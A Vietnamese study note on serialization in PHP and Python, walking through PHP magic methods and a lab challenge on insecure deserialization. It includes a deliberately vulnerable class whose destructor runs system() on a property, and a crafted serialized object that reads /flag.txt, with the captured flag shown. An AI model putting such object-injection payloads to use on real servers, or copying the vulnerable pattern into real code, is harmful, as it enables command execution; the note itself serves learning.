![image](https://hackmd.io/_uploads/r1l-R0l_xg.png)

Làm thế nào để có thể di chuyển dữ liệu từ server này sang server khác?
-->Dữ liệu phức tạp, được chia nhỏ thành từng phần tuần tự
-->Sau đó các dữ liệu đơn giản được ghép lại với nhau theo số thứ tự đã đánh sẵn

Ứng dụng trong lập trình:
```
<?php
    class User{
        public $id;
        public $name;
        
        public function __construct($id, $name){
            $this->id = $id;
            $this->name = $name;
        }
        
        public function displayInfo(){
            echo "ID: {$this->id}, Name: {$this->name}\n";
        }
    }
    $userHarry = new User(1, 'Harry');
    print_r($userHarry);
?>
```
![image](https://hackmd.io/_uploads/S1EBk1Z_ee.png)
Vào `https://onlinephp.io` để gõ code 
![image](https://hackmd.io/_uploads/SJu_xybugl.png)
Ta thử in ra kết quả của phương thức `displayInfo()`
```
<?php
    class User{
        public $id;
        public $name;
        
        public function __construct($id, $name){
            $this->id = $id;
            $this->name = $name;
        }
        
        public function displayInfo(){
            echo "ID: {$this->id}, Name: {$this->name}\n";
        }
    }
    $userHarry = new User(1, 'Harry');
    print_r($userHarry->displayInfo());
?>
```
![image](https://hackmd.io/_uploads/HkHK-yZdlx.png)

Làm thế nào để di chuyển Object $userHarry?
Vì nó phức tạp nên ta sẽ cắt nhỏ nó ra và đánh STT (serialize) -->Dùng hàm serialize trong PHP để cắt nhỏ dữ liệu
Sau khi cắt nhỏ ra rồi thì ta sẽ nối nó lại tuần tự (deserialize hoặc unserialize) -->Dùng hàm deserialize trong PHP để nối lại dữ liệu 
```
<?php
	class User{
        public $id;
        public $name;
        
        public function __construct($id, $name){
            $this->id = $id;
            $this->name = $name;
        }
        
        public function displayInfo(){
            echo "ID: {$this->id}, Name: {$this->name}\n";
        }
    }
    $userHarry = new User(1, 'Harry');
    print("displayInfo(): ");
    print($userHarry->displayInfo());
    $serialized =  serialize($userHarry);
    print("serialize: ");
    print_r($serialized);
    print("\n");
    print("deserialize: \n");
    print_r(unserialize($serialized));
?>
```
![image](https://hackmd.io/_uploads/S1dqB1b_lg.png)

**a. Serialization**
Serialization là công việc **chuyển hoá tuần tự** một **cấu trúc dữ liệu phức tạp** như mảng (array), đối tượng (object) thành **thứ đơn giản**, **dễ lưu trữ** và **dễ truyền đi**

**VD:** 
`$userHarry = new User(1, 'Harry');`
-->Output: `User Object([id] => 1, [name] => Harry)`
Chuyển hoá:
`$serialized = serialize($userHarry);`
-->Output: `O:4:"User":2:{s:2:"id";i:1;s:4:"name";s:5:"Harry";}`

Đoạn `O:4:"User":2`
**Loại**: Đối tượng Kí hiệu là O (Object)
**Độ dài tên lớp**: 4 (User)
**Tên lớp**: User
**Số lượng thuộc tính**: 2

Các thuộc tính:
+) Đoạn `s:2:"id";i:1`:
**Loại**: Chuỗi Kí hiệu là s (String)
**Độ dài tên thuộc tính**: 2 (id)
**Tên thuộc tính**: id
**Loại giá trị**: Số nguyên Kí hệu là i (Interger)
**Giá trị của thuộc tính**: 1

+) Đoạn `s:4:"name";s:5:"Harry"`:
**Loại**: Chuỗi Kí hiệu là s (String)
**Độ dài tên thuộc tính**: 4 (name)
**Tên thuộc tính**: name
**Loại giá trị**: Chuỗi Kí hệu là s (String)
**Độ dài giá trị thuộc tính**: 5
**Giá trị của thuộc tính**: Harry

VD:
Array Táo Chuối Dừa Khoai
-->`$hoaqua = array("Táo", "Chuối", "Dừa", "Khoai");`
Đây là đoạn code của mình, sau khi chạy xong, biến `$hoaqua` được lưu trong memory, sẽ có những con trỏ để gọi nó ra. Vậy làm thế nào để bê con trỏ đi chỗ khác được-->Mình phải biến nó thành dạng tuần tự
Chuyển hoá:
`$serialized = serialize($hoaqua);`
-->Output: `a:4:{i:0;s:4:"Táo";i:1;s:7:"Chuối";i:2;s:5:"Dừa", i:3;s:5:"Khoai";}`

Loại: Mảng Kí hiệu a (Array)
Số lượng phần tử: 4

Các phần tử:
+) Đoạn `i:0;s:4:"Táo"`:
**Khoá**: 0
**Loại giá trị**: Chuỗi Kí hiệu s (String)
**Số từ cấu tạo nên tên phần tử**: 4 (Táo)
**Giá trị**: Táo
+) Đoạn `i:1;s:7:"Chuối"`:
**Khoá**: 1
**Loại giá trị**: Chuỗi Kí hiệu s (String)
**Giá trị**: Chuối
+) Đoạn `i:2;s:5:"Dừa"`:
**Khoá**: 2
**Loại giá trị**: Chuỗi Kí hiệu s (String)
**Giá trị**: Dừa
+) Đoạn `i:3;s:5:"Khoai"`:
**Khoá**: 3
**Loại giá trị**: Chuỗi Kí hiệu s (String)
**Giá trị**: Khoai

```
<?php
    $hoaqua = array("Táo", "Chuối", "Dừa", "Khoai");
    $serialized = serialize($hoaqua);
    print($serialized);
    print("\n");
    print_r(unserialize($serialized));
?>
```
![image](https://hackmd.io/_uploads/r1EAhYZdgg.png)

Biến thứ phức tạp (Object) thành đơn giản (Chuỗi hoặc Một loạt các byte dữ liệu (Đọc 1 file, thay vì đọc từng dòng thì ta đọc từng byte một))
-->Có thể in ra ngoài màn hình được (như PHP thì tui dùng print thì in chuỗi được, nhưng với Object phải dùng print_r) cũng như lưu vào trong database được
Sau khi biến thành thứ đơn giản xong, ta chỉ việc mang chuỗi đó vứt sang server khác (2 thằng chung nhau một database, 1 thằng lưu vào database, thằng còn lại thì đọc ra)
![image](https://hackmd.io/_uploads/rJE7l9Wdxe.png)


Python Serialize (Trả về chuỗi Byte), Golang Serialize, Java Serialize

**b. Deserialize**
Deserialize là công việc **chuyển hoá tuần tự dữ liệu đơn giản** (chuỗi, các byte) thành thứ có **cấu trúc dữ liệu phức tạp** như mảng (array), đối tượng (object)

VD:
`0:4:"User":2:{s:2:"id";i:1;s:4:"name";s:5:"Harry";}`
Chuyển hoá:
-->Output:
```
__PHP_Incomplete_Class Object
(
    [__PHP_Incomplete_Class_Name] => User
    [id] => 1
    [name] => Harry
)
```
Code:
```
<?php
    $string = "O:4:\"User\":2:{s:2:\"id\";i:1;s:4:\"name\";s:5:\"Harry\";}";
    hoặc
    $string = 'O:4:"User":2:{s:2:"id";i:1;s:4:"name";s:5:"Harry";}';
    print_r(unserialize($string));    
?>
```
![image](https://hackmd.io/_uploads/SJP5GcZOge.png)
```
<?php
	class User{
        public $id;
        public $name;
        
        public function __construct($id, $name){
            $this->id = $id;
            $this->name = $name;
        }
        
        public function displayInfo(){
            echo "ID: {$this->id}, Name: {$this->name}\n";
        }
    }
    $userHarry = new User(1, 'Harry');
    print("Truoc khi serialize: ");
    print($userHarry->displayInfo());
    $serialized =  serialize($userHarry);
    print("Sau khi serialize: ");
    echo($serialized);
    print("\n");
    print("Sau khi deserialize: ");
    print_r(unserialize($serialized)->displayInfo());
?>
```
![image](https://hackmd.io/_uploads/Bk-5dqWOgg.png)

Có rất nhiều cách để lưu lại trạng thái (trong đồng bộ dữ liệu), serialize và deserialize chỉ là 1 trong những cách đó thôi

File XML, JSON đều là Object (data được lưu dưới dạng cấu trúc)
Chuyển nó sang HTTP Request, gửi đi ra ngoài cũng là 1 dạng từ file data ban đầu chuyển sang bên kia nó vẫn là XML

Người ta cần làm ra nhiều thứ công nghệ để phục vụ cho nhiều mục tiêu khác nhau. 
VD như thiết bị IoT làm sao có thể lưu được vào database. Như việc hẹn giờ trong điều khiển điều hoà, đồng hồ, làm thế nào để nó biết được vào đúng giờ đó thì nó tự động kêu.


**Vấn đề**: Nếu Server HCM ko khai báo trước một khung xương Object User. Mà tiếp nhận một chuỗi serialized thì có tái tạo được không?

![image](https://hackmd.io/_uploads/ryIL1sW_ee.png)

-->Không được, nó như gửi hàng mà ko kèm hướng dẫn sử dụng vậy, nó sẽ không biết nên tái tạo dữ liệu như nào.
-->Nó chỉ truyền đi được khi trên server HCM có class Object User đã, Server HN và server HCM phải tự quy định với nhau cũng một format trước đã.

Hoặc là chúng ta phải đoán được class này là class gì (fuzzing). Ví dụ mình code framework là Laravel, trong Laravel có nhiều Object, thì chúng ta tìm Object trong đống đó rồi định nghĩa trên server HCM -->Nó sẽ chạy được

Khi ta ko định nghĩa trên server class đó, nó sẽ báo lỗi, và lỗi đó là lỗi Server-Side --> 500 Internal Server Error
Áp dụng điều đó vào phương pháp tìm kiếm black box: Tìm kiếm tất cả vị trí có khả năng bị deserialize
-->Chèn vào 1 đoạn đã được serialize mà nó ko tồn tại trên server (class Admin chả hạn, server HCM chỉ có class User) để xem nó có xử lí hay ko
VD: `O:5:"Admin":2:{s:2:"id";i:1;s:4:"name";s:5:"Harry";}`

**Serialization & Deserialization trong từng ngôn ngữ lập trình**

**A. PHP**

Trong PHP, serialize hỗ trợ serialization, unserialize hỗ trợ deserialization
`serialize()` -->Chuyển object thành chuỗi
`unserialize()` -->Chuyển chuỗi thành object
Và chuỗi đấy phải có quy tắc lưu trữ 
```
class User{
        public $name;
        
        public function __construct($name){
            $this->name = $name;
        }
        
        public function displayInfo(){
            echo "Name: {$this->name}\n";
        }
}
```

```
$user = new User("Alice", "alice@example.com");
$serializedUser = serialize($user);

$deserializedUser = unserialize($serializedUser);
$deserializedUser->displayUserInfo();
```

**Chall: Serialization & Deserialization Playground**
Trong Playground này, bạn sẽ có cơ hội tìm hiểu và thực hành về quá trình Serialization (tuần tự hóa) và Deserialization (giải tuần tự hóa) trong PHP. Quá trình Serialization chuyển đổi dữ liệu phức tạp (như đối tượng hoặc mảng) thành một chuỗi, cho phép lưu trữ hoặc truyền dữ liệu dễ dàng hơn. Deserialization là quá trình ngược lại, khôi phục chuỗi đó thành cấu trúc dữ liệu gốc.

Mục tiêu Mục tiêu của bài tập này là đọc nội dung của file /flag.txt, trong đó chứa một chuỗi bí mật với định dạng CHH{XXX}

![image](https://hackmd.io/_uploads/B1QAfnWOxg.png)

class.php
```
<?php
    if (__FILE__ == $_SERVER['SCRIPT_FILENAME']) {
        highlight_file(__FILE__);
    }

    class SafeClass {
        public $message;

        // Phương thức khởi tạo
        public function __construct($message) {
            $this->message = $message;
        }

        // Phương thức __wakeup sẽ được gọi khi đối tượng được unserialize()
        public function __wakeup() {
            echo "__wakeup() called<br>";
        }

        // Phương thức __destruct sẽ được gọi khi đối tượng bị hủy
        public function __destruct() {
            echo "__destruct() called<br>";
        }
    }

    class DemoClass {
        public $data;
        
        public function __construct($data) {
            $this->data = $data;
        }
    }

    class VulnerableClass {
        public $data;
        public $cmd;

        // Phương thức khởi tạo
        public function __construct($data, $cmd) {
            $this->data = $data;
            $this->cmd = $cmd;
            echo "__construct() called with data: " . $data . "<br>";
        }

        // Phương thức __unserialize sẽ được gọi khi unserialize() trên một đối tượng
        public function __unserialize(array $data): void {
            $this->data = $data['data'] ?? 'No data provided';
            $this->cmd = $data['cmd'] ?? 'No command provided';
            echo "__unserialize() called";
        }

        // Phương thức __wakeup sẽ được gọi khi đối tượng được unserialize()
        public function __wakeup() {
            echo "__wakeup() called<br>";
        }

        // Phương thức __destruct sẽ được gọi khi đối tượng bị hủy (kết thúc)
        public function __destruct() {
            system($this->cmd);
            echo "__destruct() called<br>";
        }
    }


    // $objectDemoClass = new DemoClass("Sample Data");
    // $serializedObjectDemoClass = serialize($objectDemoClass);
    // echo "Serialized Object Demo Class: <br><pre>" . $serializedObjectDemoClass . "</pre>";
    // O:9:"DemoClass":1:{s:4:"data";s:11:"Sample Data";}

    // $objectVulnerableClass = new VulnerableClass("Sample Data", "ls -la");
    // $serializedObjectVulnerableClass = serialize($objectVulnerableClass);
    // echo "Serialized Object Vulnerable Class: <br><pre>" . $serializedObjectVulnerableClass . "</pre>";
    // O:15:"VulnerableClass":2:{s:4:"data";s:11:"Sample Data";s:3:"cmd";s:6:"ls -la";}

    // $objectSafeClass = new SafeClass("Sample Data");
    // $serializedObjectSafeClass = serialize($objectSafeClass);
    // echo "Serialized Object Safe Class: <br><pre>" . $serializedObjectSafeClass . "</pre>";
    // O:9:"SafeClass":1:{s:7:"message";s:11:"Sample Data";}
?>
```

**Các phương thức ma thuật trong PHP**
PHP có một số phương thức đặc biệt được gọi là "phương thức ma thuật" (magic methods), bắt đầu bằng hai dấu gạch dưới (__). Các phương thức này được PHP tự động gọi trong một số trường hợp nhất định.

`__construct()`: Được gọi khi một đối tượng được tạo.

`__sleep()`: Được gọi trước khi một đối tượng được tuần tự hóa (serialize). Phương thức này phải trả về một mảng chứa tên các thuộc tính cần được tuần tự hóa.

`__wakeup()`: Được gọi sau khi một đối tượng được giải tuần tự hóa (unserialize). Mục đích của nó là để thiết lập lại bất kỳ tài nguyên nào mà đối tượng có thể đã mất trong quá trình tuần tự hóa.

_`_unserialize()`: Là một phương thức thay thế cho `__wakeup()` và `__sleep()`, được sử dụng trong các phiên bản PHP mới hơn.
`__destruct()`: được gọi khi script kết thúc hoặc khi đối tượng không còn được sử dụng và bộ thu gom rác của PHP quyết định dọn dẹp nó (để làm giảm dung lượng ram).


Thử Dán chuỗi mẫu là một mảng: `{"name": "John Doe", "age": 30, "skills": ["PHP", "JavaScript", "HTML"]}` và chọn Serialize
![image](https://hackmd.io/_uploads/HkDzQnWugx.png)
![image](https://hackmd.io/_uploads/SyZP72ZOlx.png)
Thu được một chuỗi sau khi Serialize: `a:3:{s:4:"name";s:8:"John Doe";s:3:"age";i:30;s:6:"skills";a:3:{i:0;s:3:"PHP";i:1;s:10:"JavaScript";i:2;s:4:"HTML";}}`

Vậy nếu ta truyền vào một chuỗi để Deserialize, mà chuỗi đó lại định nghĩa một Class, Class đó đã được định nghĩa sẵn trên server thì sao?

```
<?php
    class VulnerableClass {
        public $data;
        public $cmd;

        // Phương thức khởi tạo
        public function __construct($data, $cmd) {
            $this->data = $data;
            $this->cmd = $cmd;
            echo "__construct() called with data: " . $data . "<br>";
        }

        // Phương thức __unserialize sẽ được gọi khi unserialize() trên một đối tượng
        public function __unserialize(array $data): void {
            $this->data = $data['data'] ?? 'No data provided';
            $this->cmd = $data['cmd'] ?? 'No command provided';
            echo "__unserialize() called";
        }

        // Phương thức __wakeup sẽ được gọi khi đối tượng được unserialize()
        public function __wakeup() {
            echo "__wakeup() called<br>";
        }

        // Phương thức __destruct sẽ được gọi khi đối tượng bị hủy
        public function __destruct() {
            system($this->cmd);
            echo "__destruct() called<br>";
        }
    }
    
   

   $vul = new VulnerableClass("abc", "xyz");
   print("\n");
   $aa = ['data' => 'aa', 'cmd' => 'cat /flag.txt' ];
   print($vul->__unserialize($aa));
   $serialized = serialize($vul);
   print("\n");
   print($serialized)
    
?>

```

Ta để ý trong phương thức destruct có câu lệnh của hệ thống: `system($this->cmd);`
![image](https://hackmd.io/_uploads/BJxPV2Z_ex.png)
Copy chuỗi `O:15:"VulnerableClass":2:{s:4:"data";s:2:"aa";s:3:"cmd";s:13:"cat /flag.txt";}` và Deserialize nó
![image](https://hackmd.io/_uploads/BJF2whZdxe.png)
![image](https://hackmd.io/_uploads/H1v6PhW_ee.png)
Flag: `CHH{PHP_S3r1aliz4tiOn_D3ser1aliz4tiOn_46760035354d237310cab6a0e1cfc269}`

**Magic Methods**:
Tất cả các phương thức được bắt đầu bởi dấu __ là những phương thức được sử dụng bởi PHP

```
__construct()
__destruct()
__call()
__CallStatic()
__get()
__set()
__isset()
__unset()
__sleep()
__wakeup()
__serialize()
__toString()
__invoke()
__set_state()
__clone()
__debugInfo()
```
Giải thích 1 số Megic Method:
+) `__construct()`:
**Mô tả**: Phương thức khởi tạo (constructor) được gọi khi một object mới của class được tạo ta
**Thời điểm gọi**: Tự động gọi khi một object mới được khởi tạo bằng từ khoá new
**VD**:
```
class Example{
    public fucntion __construct(){
        echo "Object created!";
    }
}

$obj = new Example(); //Output: Object created!
```
![image](https://hackmd.io/_uploads/HJUWieG_xe.png)

+) `__destruct()`:
**Mô tả**: Phương thức huỷ (destructor) được gọi khi object ko còn được sử dụng hoặc chương trình kết thúc
**Thời điểm gọi**: Tự động gọi khi object bị huỷ hoặc ko còn tham chiếu nào tới object
**VD**:
```
class Example{
    public fucntion __destruct(){
        echo "Object destroyed!";
    }
}
$obj = new Example();
unset($obj); //Output: Object destroyed!
```

![image](https://hackmd.io/_uploads/Hk5E3eMulx.png)

Hàm `unset()` trong PHP dùng để hủy bỏ một biến, một phần tử mảng hoặc một thuộc tính đối tượng.
Khi bạn dùng `unset()`, biến đó sẽ bị xóa hoàn toàn khỏi bộ nhớ, và nó sẽ không còn tồn tại nữa. Sau khi `unset()`, việc cố gắng truy cập biến đó sẽ gây ra lỗi `Undefined variable` (biến chưa được định nghĩa).
```
<?php
// Hủy bỏ một biến
$name = "Alice";
unset($name);
// Cố gắng in ra $name sẽ gây lỗi
// echo $name;

// Hủy bỏ một phần tử mảng
$fruits = ["apple", "banana", "cherry"];
unset($fruits[1]);
// Mảng $fruits bây giờ chỉ còn ["apple", "cherry"], và chỉ số của "cherry" vẫn là 2
print_r($fruits);

// Hủy bỏ một thuộc tính đối tượng
class User {
    public $id;
    public $name;
}
$user = new User();
$user->id = 1;
$user->name = "Bob";
unset($user->name);
// Thuộc tính 'name' đã bị xóa khỏi đối tượng
print_r($user);
?>
```
![image](https://hackmd.io/_uploads/B1fmTezdlg.png)

+) `__call()`:
Mô tả: Được gọi khi cố gắng gọi một phương thức (không phải phương thức tĩnh) không tồn tại hoặc không thể truy cập từ bên ngoài
Thời điểm gọi: Khi gọi một phương thức không tồn tại trên object
VD:
```
<?php
class Example {
    public function __call($name, $arguments){
		echo "Method '$name' does not exist";
		print_r($arguments);
	}
}

$obj = new Example();
$obj->nonExistentMethod("dua", "chuoi"); //Output: Method 'nonExistentMethod' does not exist
```
![image](https://hackmd.io/_uploads/ByuuRxfOgl.png)

Nếu tồn tại Method:
```
<?php
class Example {
    public function __call($name, $arguments){
		echo "Method '$name' does not exist";
		print_r($arguments);
	}
	public function ExistentMethod(array $data){
		echo "ton tai method";
	}
}

$obj = new Example();
$obj->ExistentMethod(["dua", "chuoi"]); 
?>
```
![image](https://hackmd.io/_uploads/SkGbc-fdgl.png)


+) `__callStatic()`:
Mô tả: Được gọi khi cố gắng gọi một phương thức tĩnh (static) không tồn tại hoặc không thể truy cập.
Thời điểm gọi: Khi gọi một phương thức tĩnh không tồn tại
VD:
```
<?php
class Example {
    public static function __callStatic($name, $arguments){
		echo "Method '$name' does not exist";
		print_r($arguments);
	}
}

Example::nonExistentStaticMethod("dua", "chuoi"); //Output: Method 'nonExistentMethod' does not exist
?>
```
![image](https://hackmd.io/_uploads/B1dWuWGOll.png)

Nếu có tồn tại phương thức tĩnh:
```
<?php
class Example {
    public static function __callStatic($name, $arguments){
		echo "Method '$name' does not exist";
		print_r($arguments);
	}
	public static function ExistentStaticMethod(array $data){
		echo "ton tai method";
	}
}

Example::ExistentStaticMethod(["dua", "chuoi"]); 
?>
```
![image](https://hackmd.io/_uploads/HyfXKWz_ex.png)


+) `__get()`:
**Mô tả**: Được gọi khi truy cập một thuộc tính không tồn tại hoặc không thể truy cập từ bên ngoài
**Thời điểm gọi**: Khi truy cập một thuộc tính không tồn tại hoặc không thể truy cập
**VD**: 
```
<?php
class Example {
	public $data = ['name' => 'Alice'];
	
	public function __get($name){
		echo ("day la private\n");
		return $this->data[$name] ?? null;
	}
}
$obj = new Example();
echo $obj->aaa;
?>
```

Vì thuộc tính aaa ko tồn tại --> sẽ gọi đến method `__get($name)` với `$name` là thuộc tính ta gọi tới (ở đây là `aaa`), method này sẽ trả về phần tử của mảng `$data` với key là `$name` --> `$data['aaa']`
Nhưng vì ko có nên nó sẽ chỉ in ra chuỗi `day la private`
![image](https://hackmd.io/_uploads/S1ly3bWMOll.png)

VD khác:
```
<?php
class Example {
	public $data = ['name' => 'Alice', 'age' => '1'];
    
	public function __get($name){
		echo ("day la private\n");
		return $this->data[$name] ?? null;
	}
}
$obj = new Example();
print_r ($obj->data);
?>
```
Vì thuộc tính data ở trạng thái public, nên nó sẽ in ra thuộc tính đó và ko gọi method __get($name)
![image](https://hackmd.io/_uploads/HylV5r-Mdxx.png)

VD khác:
```
<?php
class Example {
	private $data = ['name' => 'Alice', 'age' => '1'];
	
	public function __get($name){
		echo ("day la private\n");
		return $this->data[$name] ?? null;
	}
}
$obj = new Example();
print_r ($obj->age);
?>
```
Ở đây do ko tồn tại thuộc tính age, nên nó sẽ gọi method `__get($name)` với `$name` chính là thuộc tính mà ta muốn gọi (tức `age`) --> `$data['age']` (tức = 1)
![image](https://hackmd.io/_uploads/Hk8Q8ZGdee.png)

+) `__set()`:
**Mô tả**: Được gọi khi gán giá trị cho một thuộc tính không tồn tại hoặc không thể truy cập
**Thời điểm gọi**: Khi gán giá trị cho một thuộc tính không tồn tại
**VD**: 
```
class Example {
    private $data = ['age' => 23];
    
    public function __set($name, $value){
    	 $this->data[$name] = $value;
    	 echo "attribute is private\n";
    	 echo $this->data[$name];
    }
}

$obj = new Example();
$obj->age = 25;
```
![image](https://hackmd.io/_uploads/Sylk6bGOge.png)

Nếu thuộc tính public:
```
class Example {
    public $data = ['age'=> 23];
    
    public function __set($name, $value){
    	 $this->data[$name] = $value;
    	 echo $this->data[$name];
    }
}

$obj = new Example();
$obj->data['age'] = 25;
print_r($obj->data);
?>
```
![image](https://hackmd.io/_uploads/rkIHnZzOgg.png)

+) `__isset()`:
**Mô tả**: Được gọi khi sử dụng `isset()` hoặc `empty()` trên một thuộc tính không tồn tại hoặc không thể truy cập
**Thời điểm gọi**: Khi kiểm tra một thuộc tính không tồn tại với `isset()` hoặc `empty()`
VD:
```
<?php
class Example {
    private $data = ['name' => 'Alice'];
    
    public function __isset($name):bool{
    	 echo "can use isset() with '$name' because attribute is private\n";
    	 return isset($this->data[$name]);
    }
}

$obj = new Example();
echo isset($obj->name);
?>
```
![image](https://hackmd.io/_uploads/BypbPMG_ll.png)

Nếu sử dụng method isset() đối với thuộc tính có thể truy cập được
```
<?php
class Example {
    public $data = ['name' => 'Alice'];
    
    public function __isset($name){
    	 echo "can use isset() with '$name' because attribute is private\n";
    	 echo isset($this->data[$name]);
    }
}

$obj = new Example();
echo isset($obj->data);
?>
```
![image](https://hackmd.io/_uploads/BJnl4fMdgg.png)

+) `__wakeup()`:
Mô tả: Được gọi khi unserialize object, thường được dùng để khôi phục các kết nối hoặc trạng thái
Thời điểm gọi: Khi unserialize() được gọi trên object
VD:
```
<?php
class Example {
    public function __wakeup(){
    	echo "Object unserialized!";
    }
}

unserialize(serialize(new Example()));
?>
```
![image](https://hackmd.io/_uploads/ryXsSGzOge.png)

+) `__serialize()`:
**Mô tả**: Được gọi khi object được serialize (PHP 7.4 trở lên)
**Thời điểm gọi**: Khi `serialize()` được gọi
**VD**:
```
<?php
class Example {
    public function __serialize():array{
    	echo "Object serialized!\n";
    	return [];
    }
}

print(serialize(new Example()));
?>
```
![image](https://hackmd.io/_uploads/By4yufMOxe.png)

+) `__unserialize()`:
Mô tả: Được gọi khi object được unserialize (PHP 7.4 trở lên)
Thời điểm gọi: Khi `unserialize()` được gọi (giống method `__wakeup()` (từ bản ngày xưa) và `__sleep()`)
VD:
```
class Example {
	
	public $data;
	public function __construct($data){
		$this->data = $data;
	}
    public function __unserialize($data){
    	echo "Object unserialized!\n";
    	print_r ($data);
    }
}
$aa = new Example("hehke");
print_r($aa);
$aaa = serialize($aa);
$kk = unserialize($aaa);
print_r($kk); //mất giá trị của "data" do method __unserialize($data) được gọi
```
![image](https://hackmd.io/_uploads/ryoXpzzuel.png)
![image](https://hackmd.io/_uploads/BJ49pzG_le.png)

+) `__toString()`:
**Mô tả**: Được gọi khi object được chuyển thành chuỗi (ví dụ echo)
**Thời điểm gọi**: Khi object được in ra hoặc nối với chuỗi
**VD**:
```
<?php
class Example {
	
	public function __toString(){
		return "Example object " . "abc";
	}
}
echo new Example();
?>
```
![image](https://hackmd.io/_uploads/Sy9aRzG_ge.png)

+) `__invoke()`:
**Mô tả**: Được gọi khi object được gọi như một hàm
**Thời điểm gọi**: Khi object được sử dụng như một hàm
**Lưu ý**: trong PHP, nếu một đối tượng không có phương thức `__invoke()`, nó không thể được gọi như một hàm.
**VD**:
```
<?php
class Example {
	public $data;
	public function __construct($data){
		$this->data = $data;
	}
	public function __invoke($name){
		echo "Object called as function\n";
		return $this->data . ", " . $name . "!";
	}
}
$obj = new Example("Hello");
echo $obj("hehe");
?>
```
![image](https://hackmd.io/_uploads/HkBVQQMule.png)
![image](https://hackmd.io/_uploads/H12LQQG_gl.png)

+) `__debugInfo()`:
**Mô tả**: Được gọi khi sử dụng `var_dump()`, `print_r()`, hoặc `var_export()` trên object, để kiểm soát thông tin hiển thị
**Thời điểm gọi**: Khi `var_dump()`, `print_r()`, hoặc `var_export()` được gọi
**Lưu ý**: Hàm `var_dump()` trong PHP dùng để hiển thị thông tin chi tiết về một biến hoặc nhiều biến.

`var_dump()` sẽ hiển thị các thông tin sau:

* `Kiểu dữ liệu` của biến (ví dụ: `int, string, array, object`).

* `Giá trị` của biến.

* `Kích thước` hoặc `độ dài` của biến (ví dụ: số phần tử trong mảng, số ký tự trong chuỗi).

* `Cấu trúc` của các biến phức tạp như mảng và đối tượng, bao gồm cả kiểu dữ liệu và giá trị của từng phần tử.
* VD:
```
<?php
$a = 123;
$b = "Hello World";
$c = [1, 2, "three"];
$d = (object)['name' => 'Alice', 'age' => 30];

var_dump($a, $b, $c, $d);
?>
```
-->Output:
```
int(123)
string(11) "Hello World"
array(3) {
  [0]=>
  int(1)
  [1]=>
  int(2)
  [2]=>
  string(5) "three"
}
object(stdClass)#1 (2) {
  ["name"]=>
  string(5) "Alice"
  ["age"]=>
  int(30)
}
```
**VD**:
```
<?php
class Example {
	public $data;

    public function __construct($data){

    $this->data = $data;
    }
    
	public function __debugInfo(){
		return ['custom' => 'info'];
	}
	
}
var_dump(new Example("hehe"));
?>
```

![image](https://hackmd.io/_uploads/BJ9lDmG_eg.png)
Tại sao khi thêm `__debugInfo()` thì Ouput là: 
```
object(Example)#1 (1) {
  ["custom"]=>
  string(4) "info"
}
```
-->`__debugInfo()` là một phương thức ma thuật của PHP, được tự động gọi khi bạn sử dụng các hàm gỡ lỗi như `var_dump()`, `print_r()`, hoặc `var_export()` trên một đối tượng.
**Mục đích**: Phương thức này cho phép bạn tùy chỉnh cách một đối tượng được hiển thị trong các công cụ gỡ lỗi. Thay vì hiển thị tất cả các thuộc tính của đối tượng, bạn có thể chọn chỉ hiển thị những thông tin mà bạn muốn.
**Cách hoạt động**: Khi `var_dump()` được gọi, PHP sẽ kiểm tra xem đối tượng có phương thức `__debugInfo()` không.
* Nếu có, PHP sẽ gọi phương thức này và hiển thị mảng kết hợp mà nó trả về.
* Nếu không, PHP sẽ hiển thị tất cả các thuộc tính của đối tượng một cách mặc định.


Khi khai thác Insecure Deserialization trong PHP, ta cần phải tìm những `Class có các hành vi nhạy cảm` (đọc file, thực thi lệnh hệ thống) `nằm trong` những `Magic Method`
```
<?php
class VulnerableClass {
        public $data;
        public $cmd;

        // Phương thức khởi tạo
        public function __construct($data, $cmd) {
            $this->data = $data;
            $this->cmd = $cmd;
            echo "__construct() called with data: " . $data . "<br>";
        }

        // Phương thức __unserialize sẽ được gọi khi unserialize() trên một đối tượng
        public function __unserialize(array $data): void {
            $this->data = $data['data'] ?? 'No data provided';
            $this->cmd = $data['cmd'] ?? 'No command provided';
            echo "__unserialize() called";
        }

        // Phương thức __wakeup sẽ được gọi khi đối tượng được unserialize()
        public function __wakeup() {
            echo "__wakeup() called<br>";
        }

        // Phương thức __destruct sẽ được gọi khi đối tượng bị hủy
        public function __destruct() {
            system($this->cmd);
            echo "__destruct() called<br>";
        }
}
?>
```
-->Có thể sử dụng Class VulnerableClass vì Magic Function có gọi tới hàm nhạy cảm (`system($this->cmd)`)

```
<?php
class DemoClass {
        public $data;
        
        public function __construct($data) {
            $this->data = $data;
        }
}
?>
```
-->Không thể sử dụng Class này vì không có Magic function

```
<?php
class SafeClass {
        public $message;

        // Phương thức khởi tạo
        public function __construct($message) {
            $this->message = $message;
        }

        // Phương thức __wakeup sẽ được gọi khi đối tượng được unserialize()
        public function __wakeup() {
            echo "__wakeup() called<br>";
        }

        // Phương thức __destruct sẽ được gọi khi đối tượng bị hủy
        public function __destruct() {
            echo "__destruct() called<br>";
        }
}
?>
```
-->Không thể sử dụng Class này vì Magic Function ko có các hàm nhạy cảm như Đọc file, Ghi file, hoặc Thực thi lệnh hệ thống

**B. Python**

Trong Python, pickle là một thư viện hỗ trợ serialization và deserialization

Pickle là quá trình chuyển đổi (tuần tự hóa) một đối tượng Python thành một chuỗi bytes để lưu trữ hoặc truyền đi (ví dụ: ghi ra file, gửi qua mạng).

Unpickle là quá trình chuyển đổi ngược lại (giải tuần tự hóa), tức là từ chuỗi bytes đó khôi phục lại đối tượng Python ban đầu.

pickle: tuần tự hóa (serialize)
unpickle: giải tuần tự hóa (deserialize)

`pickle.dump()`--> dump ra file (tức bên trong nó phải là đường dẫn 1 file nằm trên server)
`pickle.dumps()` --> dump ra byte binary (String)
`pickle.load()` --> load từ file (tức bên trong nó phải là đường dẫn 1 file nằm trên server, và nội dung file đó đã được serialize)
`pickle.loads()` -->load từ byte binary (String)

```
import pickle

class User:
    def __init__(self, name, age, email):
        self.name = name
        
    def __repr__(self):
        return f"User(name='{self.name}')"

users = [
    User("Alice", 30, "alice@example.com"),
    User("Bob", 25, "bob@example.com"),
]

a = pickle.dumps(users)
print(a)
print("\n")
print(pickle.loads(a))
```
Kí hiệu `b` ở đầu tức là binary
![image](https://hackmd.io/_uploads/HJtDVSzuex.png)

```
import pickle

class User:
    def __init__(self, name, age, email):
        self.name = name
        
    def __repr__(self):
        return f"User(name='{self.name}')"

users = [
    User("Alice", 30, "alice@example.com"),
    User("Bob", 25, "bob@example.com"),
]

# Ghi danh sách users ra file pickle
with open("pickle_test.txt", "wb") as f:
    pickle.dump(users, f)

# Đọc lại danh sách users từ file pickle
with open("pickle_test.txt", "rb") as f:
